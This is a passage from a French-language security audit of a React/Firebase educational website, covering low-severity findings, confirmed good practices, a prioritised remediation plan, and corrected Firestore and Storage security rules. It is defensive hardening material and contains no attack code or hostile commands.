Aucune règle de `firestore.rules` ne couvre la collection `_internal_`. Firestore refusant par défaut, cette requête est **systématiquement rejetée** — pour chaque visiteur, à chaque chargement. Effets : une requête réseau inutile sur le chemin critique du rendu initial (dégradation du LCP, alors même que `TESTING.md` fixe un seuil de 3 000 ms), une erreur `permission-denied` permanente dans la console de chaque visiteur, et surtout une **pollution des journaux Firebase** qui noie les véritables tentatives d'accès non autorisées sous un bruit de fond constant — ce qui compromet toute détection d'intrusion.

### Correctif

Supprimer entièrement `testConnection()` et son appel. Un test de connectivité n'a pas sa place dans un bundle de production. Si un diagnostic reste souhaité en développement :

```ts
if (import.meta.env.DEV) {
  void getDocFromServer(doc(db, 'settings', 'site'))
    .then(() => console.debug('[firebase] connexion Firestore vérifiée'))
    .catch((error) => console.warn('[firebase] Firestore injoignable :', error));
}
```

(`settings/site` est lisible publiquement par les règles — le test réussit donc réellement.)

---

# 🔵 FAIBLE

## F-01 — Aucun en-tête de sécurité HTTP

**Localisation :** `vercel.json`

Le fichier ne définit que la réécriture SPA. Aucun en-tête `Content-Security-Policy`, `X-Frame-Options`, `X-Content-Type-Options`, `Referrer-Policy` ni `Strict-Transport-Security`. Le site est notamment intégrable en `<iframe>` sur un domaine tiers (clickjacking sur le formulaire de connexion administrateur).

**Correctif :**

```json
{
  "installCommand": "npm ci --include=optional",
  "rewrites": [{ "source": "/(.*)", "destination": "/index.html" }],
  "headers": [
    {
      "source": "/(.*)",
      "headers": [
        { "key": "X-Frame-Options", "value": "DENY" },
        { "key": "X-Content-Type-Options", "value": "nosniff" },
        { "key": "Referrer-Policy", "value": "strict-origin-when-cross-origin" },
        { "key": "Permissions-Policy", "value": "camera=(), microphone=(), geolocation=(), interest-cohort=()" },
        { "key": "Strict-Transport-Security", "value": "max-age=63072000; includeSubDomains; preload" },
        {
          "key": "Content-Security-Policy",
          "value": "default-src 'self'; script-src 'self' 'unsafe-inline' https://apis.google.com https://*.googleapis.com; style-src 'self' 'unsafe-inline'; font-src 'self' data:; img-src 'self' data: https:; connect-src 'self' https://*.googleapis.com https://*.firebaseio.com https://*.supabase.co https://securetoken.googleapis.com; frame-src https://*.firebaseapp.com https://accounts.google.com; object-src 'none'; base-uri 'self'; form-action 'self'"
        }
      ]
    }
  ]
}
```

> ⚠️ La CSP doit être testée en pré-production : la connexion Google par popup (`signInWithPopup`) est sensible aux directives `frame-src` et `connect-src`. Déployez-la d'abord en `Content-Security-Policy-Report-Only` pendant quelques jours.

## F-02 — Sensibilité à la casse des adresses email dans les autorisations

**Localisation :** `firestore.rules` lignes 29-34 ; `src/lib/firestore.ts` ligne 288

Le client normalise l'email en minuscules avant l'écriture (`normalizeEmailAddress`), mais les règles comparent au jeton brut `request.auth.token.email` sans normalisation. Un fournisseur d'identité renvoyant `Prenom.Nom@example.com` produirait un échec de correspondance : l'administrateur légitime se verrait refuser l'accès. Le comportement est *fail-closed* (refus), d'où la sévérité faible, mais c'est un incident opérationnel qui pousse souvent à assouplir les règles dans l'urgence — c'est là que naissent les vraies failles.

**Correctif :** utiliser `.lower()` dans les règles (disponible nativement) — voir `emailKey()` en annexe A.

## F-03 — Absence de journal d'audit des actions d'administration

**Localisation :** `src/lib/firestore.ts` lignes 711-758

Aucune trace n'est conservée des promotions, rétrogradations, suppressions de contenu ni révocations. Seul `createdByUid` est enregistré sur `adminAuthorizations`. En cas de compromission, il est impossible de reconstituer la chronologie ni d'identifier le compte responsable.

**Correctif :** écrire un document dans une collection `auditLogs` à chaque action sensible (`{ actorUid, actorEmail, action, targetId, at }`), en lecture réservée aux administrateurs et **sans autorisation de mise à jour ni de suppression**, même pour un administrateur :

```
match /auditLogs/{logId} {
  allow read:   if isAdmin();
  allow create: if isAdmin() && request.resource.data.actorUid == request.auth.uid;
  allow update, delete: if false;   // journal inaltérable
}
```

## F-04 — Métadonnées de gabarit résiduelles

**Localisation :** `index.html` ligne 6 ; `package.json` ligne 2 ; `README.md`

`index.html` porte encore le titre `My Google AI Studio App` et l'attribut `lang="en"` alors que le site est francophone ; `package.json` se nomme `react-example` ; le `README.md` documente un gabarit AI Studio sans rapport avec le projet, et expose publiquement l'URL du projet AI Studio d'origine. Impact sécurité marginal, mais ces éléments signalent à un attaquant un projet généré et peu durci — un signal d'opportunité. Impact SEO réel par ailleurs.

**Correctif :** `<html lang="fr">`, `<title>MathMaroc — Excellence en Mathématiques</title>`, ajout d'une `<meta name="description">`, renommage du paquet, et réécriture du README.

---

# Points positifs confirmés

Ces éléments ont été vérifiés et sont **corrects** — ils ne doivent pas être dégradés lors des corrections :

1. **Pas d'auto-élévation naïve.** `firestore.rules:111-116` empêche un utilisateur authentifié de passer son propre `role` à `admin` sans autorisation préexistante. C'est le piège classique de ce type d'architecture, et il est évité.
2. **Double désactivation de la porte dérobée de test.** `ALLOW_AUTHENTICATED_ADMIN_TEST_ACCESS` vaut `false` dans `src/admin/config/access.ts`, **et** la fonction homologue `allowAuthenticatedAdminTestAccess()` est indépendamment codée à `false` dans `firestore.rules:38-41` **et** dans `storage.rules:45-48`. Une modification accidentelle côté client ne suffirait pas à ouvrir l'accès. Excellente défense en profondeur. *Recommandation : supprimer complètement ces trois interrupteurs une fois le circuit d'autorisation par email éprouvé — un interrupteur qui n'existe pas ne peut pas être activé par erreur.*
3. **Cloisonnement des brouillons.** Les collections `courses`, `resources`, `exercises` et `exams` ne sont lisibles publiquement que si `status == 'published'`. Le contenu non publié est réellement protégé côté serveur, et le code client applique un second filtrage cohérent.
4. **Rendu Markdown sûr.** Aucun `dangerouslySetInnerHTML`, aucun `rehype-raw`, aucun `eval`. Le contenu pédagogique en Markdown/LaTeX est échappé par défaut.
5. **Gestion des secrets dans le dépôt.** `.gitignore` exclut correctement `.env*` tout en conservant `.env.example`. `.npmrc` ne contient aucun jeton d'authentification. Aucune clé de service Firebase Admin n'est présente dans le dépôt.
6. **Les clés Firebase publiques ne sont pas un secret.** Les variables `VITE_FIREBASE_*` et le contenu de `firebase-applet-config.json` (`apiKey`, `projectId`…) sont conçus pour être publics ; leur présence dans le bundle n'est **pas** une faille. La sécurité repose entièrement sur les règles — d'où l'importance des correctifs ci-dessus.
7. **Protection contre l'auto-rétrogradation.** `UserList.tsx:52-55` empêche un administrateur de retirer ses propres droits, évitant le verrouillage total de l'administration.

---

# Plan d'action priorisé

| Ordre | Action | Effort | Risque de régression |
|---|---|---|---|
| 1 | **Vérifier les policies RLS du bucket Supabase** (C-02, étape 1) | 5 min | Nul |
| 2 | **Vérifier l'existence et les règles de la base Firestore `(default)`** (É-01) | 10 min | Nul |
| 3 | Déployer les règles Firestore corrigées, *sans* la contrainte `request.query.limit` (annexe A, palier 1) | 30 min | Faible |
| 4 | Corriger `resolveUserRole` + `updateUserRole` + `revokeAdminEmail` (C-01) | 1 h | Moyen — tester la connexion admin |
| 5 | Supprimer le `define` Gemini, `testConnection`, le fallback `defaultDb` (M-01, M-04, É-01) | 30 min | Faible |
| 6 | Ajouter `limit()` + `getCountFromServer` (É-02), puis déployer le palier 2 des règles | 2 h | Moyen — tester toutes les pages |
| 7 | Neutraliser les messages d'erreur (M-02), assainir les URL (M-03) | 1 h | Faible |
| 8 | En-têtes de sécurité en `Report-Only` puis application (F-01) | 1 h | Moyen — tester la connexion Google |
| 9 | Journal d'audit (F-03), nettoyage des métadonnées (F-04) | 2 h | Nul |

> **Prérequis critique avant toute chose :** confirmer que `firebase deploy --only firestore:rules,storage:rules` a bien été exécuté au moins une fois. Des règles présentes dans le dépôt mais jamais déployées ne protègent rien. Vérification : console Firebase → Firestore → onglet *Règles* → comparer avec le contenu du fichier local.

---

# Annexe A — `firestore.rules` corrigé (palier 1, déployable immédiatement)

Ce fichier corrige C-01, É-01, É-03, F-02. Il **n'inclut pas** la contrainte `request.query.limit` (palier 2), qui ne doit être déployée qu'après le correctif applicatif É-02.

```
rules_version = '2';
service cloud.firestore {
  match /databases/{database}/documents {

    // ---------- Fonctions d'identité ----------

    function isSignedIn() {
      return request.auth != null;
    }

    function hasVerifiedEmail() {
      return isSignedIn()
        && request.auth.token.email != null
        && request.auth.token.email_verified == true;
    }

    // Normalisation systématique : évite tout échec lié à la casse (F-02)
    function emailKey() {
      return request.auth.token.email.lower();
    }

    // SOURCE DE VÉRITÉ UNIQUE pour le rôle administrateur (C-01).
    // Supprimer le document adminAuthorizations/{email} révoque l'accès immédiatement,
    // partout, sans dépendre de users/{uid}.role.
    function isAdmin() {
      return hasVerifiedEmail() && (
        request.auth.token.admin == true ||
        request.auth.token.role == 'admin' ||
        (
          exists(/databases/$(database)/documents/adminAuthorizations/$(emailKey())) &&
          get(/databases/$(database)/documents/adminAuthorizations/$(emailKey())).data.isActive == true
        )
      );
    }

    // ---------- Validateurs génériques (É-03) ----------

    function isValidStatus(value) {
      return value in ['draft', 'published'];
    }

    function str(value, maxLength) {
      return value is string && value.size() <= maxLength;
    }

    function optionalStr(data, field, maxLength) {
      return !(field in data) || str(data[field], maxLength);
    }

    function safeUrl(data, field) {
      return !(field in data)
        || data[field] == ''
        || data[field].matches('^https?://.*');
    }

    function isPublished() {
      return resource.data.status == 'published';
    }

    // ---------- Contenu pédagogique ----------

    function validCourse() {
      let d = request.resource.data;
      return d.keys().hasOnly([
          'id','title','description','content','cycleId','levelId','chapterId',
          'filiereId','filiereIds','status','difficulty','duration','youtubeUrl',
          'pdfUrl','pdfPath','coverImageUrl','coverImagePath','objectives','tags',
          'authorId','authorName','createdAt','updatedAt'
        ])
        && str(d.title, 300)
        && str(d.description, 2000)
        && str(d.content, 200000)
        && isValidStatus(d.status)
        && d.cycleId is string
        && d.levelId is string
        && d.objectives is list && d.objectives.size() <= 50
        && d.tags is list && d.tags.size() <= 30
        && safeUrl(d, 'youtubeUrl')
        && safeUrl(d, 'pdfUrl')
        && safeUrl(d, 'coverImageUrl');
    }

    function validAttachment() {
      let d = request.resource.data;
      return str(d.title, 300)
        && optionalStr(d, 'description', 3000)
        && isValidStatus(d.status)
        && safeUrl(d, 'fileUrl')
        && safeUrl(d, 'externalUrl')
        && safeUrl(d, 'correctionUrl')
        && safeUrl(d, 'imageUrl');
    }

    match /courses/{courseId} {
      allow get:            if isPublished() || isAdmin();
      allow list:           if isAdmin() || isPublished();
      allow create, update: if isAdmin() && validCourse();
      allow delete:         if isAdmin();
    }

    match /resources/{resourceId} {
      allow get:            if isPublished() || isAdmin();
      allow list:           if isAdmin() || isPublished();
      allow create, update: if isAdmin() && validAttachment();
      allow delete:         if isAdmin();
    }

    match /exercises/{exerciseId} {
      allow get:            if isPublished() || isAdmin();
      allow list:           if isAdmin() || isPublished();
      allow create, update: if isAdmin() && validAttachment();
      allow delete:         if isAdmin();
    }

    match /exams/{examId} {
      allow get:            if isPublished() || isAdmin();
      allow list:           if isAdmin() || isPublished();
      allow create, update: if isAdmin() && validAttachment();
      allow delete:         if isAdmin();
    }

    match /chapters/{chapterId} {
      allow get:    if resource.data.isActive == true || isAdmin();
      allow list:   if isAdmin() || resource.data.isActive == true;
      allow create, update: if isAdmin()
        && str(request.resource.data.title, 300)
        && request.resource.data.cycleId is string
        && request.resource.data.levelId is string;
      allow delete: if isAdmin();
    }

    match /subjects/{subjectId} {
      allow read:           if isAdmin();
      allow create, update: if isAdmin() && str(request.resource.data.name, 200);
      allow delete:         if isAdmin();
    }

    match /media/{mediaId} {
      allow read:           if isAdmin();
      allow create, update: if isAdmin() && str(request.resource.data.name, 500);
      allow delete:         if isAdmin();
    }

    // ---------- Paramètres du site (lecture publique : nom, logo, réseaux sociaux) ----------

    match /settings/{settingId} {
      allow read: if true;
      allow write: if isAdmin()
        && request.resource.data.keys().hasOnly([
            'siteName','tagline','seoDescription','contactEmail',
            'youtubeUrl','instagramUrl','facebookUrl','twitterUrl',
            'primaryColor','secondaryColor','accentColor',
            'logoUrl','logoPath','updatedAt'
          ])
        && optionalStr(request.resource.data, 'siteName', 200)
        && optionalStr(request.resource.data, 'seoDescription', 2000)
        && safeUrl(request.resource.data, 'youtubeUrl')
        && safeUrl(request.resource.data, 'instagramUrl')
        && safeUrl(request.resource.data, 'facebookUrl')
        && safeUrl(request.resource.data, 'twitterUrl')
        && safeUrl(request.resource.data, 'logoUrl');
    }

    // ---------- Autorisations administrateur (source de vérité) ----------
    //
    // AMORÇAGE : le tout premier document doit être créé MANUELLEMENT depuis la console
    // Firebase (Firestore > adminAuthorizations > ID du document = email en minuscules,
    // champ isActive = true). Aucune promotion en libre-service n'est possible : c'est
    // volontaire.

    match /adminAuthorizations/{email} {
      // Un utilisateur peut vérifier sa propre autorisation (nécessaire à la connexion),
      // mais seuls les administrateurs peuvent lister l'ensemble.
      allow get:  if isAdmin() || (hasVerifiedEmail() && emailKey() == email);
      allow list: if isAdmin();

      allow create, update: if isAdmin()
        && email == email.lower()
        && request.resource.data.keys().hasOnly(['email','isActive','createdByUid','createdAt','updatedAt'])
        && request.resource.data.email == email
        && request.resource.data.isActive is bool;

      allow delete: if isAdmin();
    }

    // ---------- Profils utilisateurs (MIROIR D'AFFICHAGE UNIQUEMENT) ----------
    //
    // IMPORTANT : users/{uid}.role n'est plus consulté pour autoriser quoi que ce soit.
    // Ce champ ne sert qu'à l'affichage dans /admin/users. Un utilisateur ne peut
    // jamais modifier son propre rôle.

    match /users/{uid} {
      allow get:  if isSignedIn() && (request.auth.uid == uid || isAdmin());
      allow list: if isAdmin();

      allow create: if isSignedIn()
        && request.auth.uid == uid
        && request.resource.data.keys().hasOnly([
            'uid','email','displayName','role','createdAt','lastLoginAt','updatedAt'
          ])
        && request.resource.data.uid == uid
        && request.resource.data.role in ['user','admin']
        // Un rôle 'admin' n'est acceptable que si l'autorisation email existe déjà.
        && (request.resource.data.role == 'user' || isAdmin())
        && optionalStr(request.resource.data, 'displayName', 200);

      allow update: if isAdmin()
        || (
          isSignedIn()
          && request.auth.uid == uid
          && request.resource.data.keys().hasOnly([
              'uid','email','displayName','role','createdAt','lastLoginAt','updatedAt'
            ])
          // Le rôle est immuable pour l'intéressé — sauf si son autorisation email
          // est active, ce qui permet la promotion automatique à la première connexion.
          && (
            (!('role' in request.resource.data) || request.resource.data.role == resource.data.role)
            || (request.resource.data.role == 'admin' && isAdmin())
            || (request.resource.data.role == 'user')
          )
        );

      allow delete: if isAdmin();
    }

    // ---------- Journal d'audit inaltérable (F-03) ----------

    match /auditLogs/{logId} {
      allow read:   if isAdmin();
      allow create: if isAdmin() && request.resource.data.actorUid == request.auth.uid;
      allow update, delete: if false;
    }

    // ---------- Refus explicite par défaut ----------

    match /{document=**} {
      allow read, write: if false;
    }
  }
}
```

**Note sur la clause `request.resource.data.role == 'user'` dans `allow update` :** elle autorise un compte à se rétrograder lui-même (jamais à se promouvoir). C'est indispensable au bon fonctionnement du correctif C-01 : lorsqu'un ex-administrateur se reconnecte après révocation de son email, `touchUserProfile(user, 'user')` doit pouvoir remettre à jour le miroir d'affichage. Aucun gain de privilège n'est possible par ce biais.

# Annexe B — `storage.rules` corrigé

```
rules_version = '2';
service firebase.storage {
  match /b/{bucket}/o {

    function isSignedIn() {
      return request.auth != null;
    }

    function hasVerifiedEmail() {
      return isSignedIn()
        && request.auth.token.email != null
        && request.auth.token.email_verified == true;
    }

    function emailKey() {
      return request.auth.token.email.lower();
    }

    // Même source de vérité unique que dans firestore.rules.
    // L'identifiant de base est celui déclaré dans firebase.json.
    function isAdmin() {
      return hasVerifiedEmail() && (
        request.auth.token.admin == true ||
        request.auth.token.role == 'admin' ||
        (
          firestore.exists(/databases/ai-studio-e0739e51-9a37-4f5e-bdda-f858a3b0087c/documents/adminAuthorizations/$(emailKey())) &&
          firestore.get(/databases/ai-studio-e0739e51-9a37-4f5e-bdda-f858a3b0087c/documents/adminAuthorizations/$(emailKey())).data.isActive == true
        )
      );
    }

    function isAllowedUpload() {
      return request.resource.size <= 20 * 1024 * 1024
        && request.resource.contentType.matches('application/pdf|image/(png|jpeg|webp)');
    }

    // Les supports pédagogiques doivent être téléchargeables par les élèves :
    // lecture publique explicite, écriture strictement réservée aux administrateurs.
    match /courses/{allPaths=**} {
      allow read:  if true;
      allow write: if isAdmin() && isAllowedUpload();
    }

    match /resources/{allPaths=**} {
      allow read:  if true;
      allow write: if isAdmin() && isAllowedUpload();
    }

    match /exercises/{allPaths=**} {
      allow read:  if true;
      allow write: if isAdmin() && isAllowedUpload();
    }

    match /exams/{allPaths=**} {
      allow read:  if true;
      allow write: if isAdmin() && isAllowedUpload();
    }

    match /media/{allPaths=**} {
      allow read:  if true;
      allow write: if isAdmin() && isAllowedUpload();
    }

    match /settings/{allPaths=**} {
      allow read:  if true;
      allow write: if isAdmin() && isAllowedUpload();
    }

    match /{allPaths=**} {
      allow read, write: if false;
    }
  }
}
```

> **Changement de comportement à valider :** les règles actuelles imposent `allow read: if isAdmin()` sur tous les dossiers, alors que le site public affiche ces fichiers à des visiteurs anonymes. Cela ne « fonctionne » aujourd'hui que parce que `getDownloadURL()` produit une URL contenant un jeton d'accès qui court-circuite les règles. Ce fonctionnement est fragile : régénérer le jeton depuis la console casse instantanément tous les liens publiés. La version ci-dessus rend la lecture publique explicite, ce qui correspond à l'usage réel d'un site pédagogique gratuit. **Si certains fichiers doivent rester confidentiels, ne les placez pas dans ces dossiers.**

---

*Audit réalisé par revue statique du code source. Il n'a pas été possible d'auditer : les policies RLS du bucket Supabase, l'état réel des règles déployées sur le projet Firebase, l'existence et la configuration de la base Firestore `(default)`, ni les variables d'environnement de production Vercel. Ces quatre points nécessitent un accès aux consoles d'administration et figurent en tête du plan d'action.*
